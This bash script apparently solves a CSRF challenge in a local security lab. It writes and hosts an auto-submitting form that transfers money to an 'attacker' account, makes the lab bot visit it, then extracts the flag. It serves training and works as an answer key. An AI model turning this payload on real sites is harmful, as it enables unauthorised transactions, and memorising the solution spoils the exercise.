#!/usr/bin/env bash
# 14 CSRF from a Kali terminal: write an auto-submitting form, host it on our (same-site) server, send it to the bot.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
cat > /tmp/wk/csrf.html <<HTML
<html><body><form id="f" action="$T/bank/transfer" method="POST">
<input name="to" value="attacker"><input name="amount" value="1000"></form>
<script>document.getElementById('f').submit()</script></body></html>
HTML
url=$(curl -s -X POST --data-binary @/tmp/wk/csrf.html $A/page/csrf.html | jq -r .url); echo "[*] hosted at $url"
curl -s -G $T/bot/visit --data-urlencode demo=14 --data-urlencode "url=$url" | jq -c .
curl -s -G $T/bank/balance --data-urlencode user=attacker | tee /tmp/wk/w14; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w14 | head -1)"
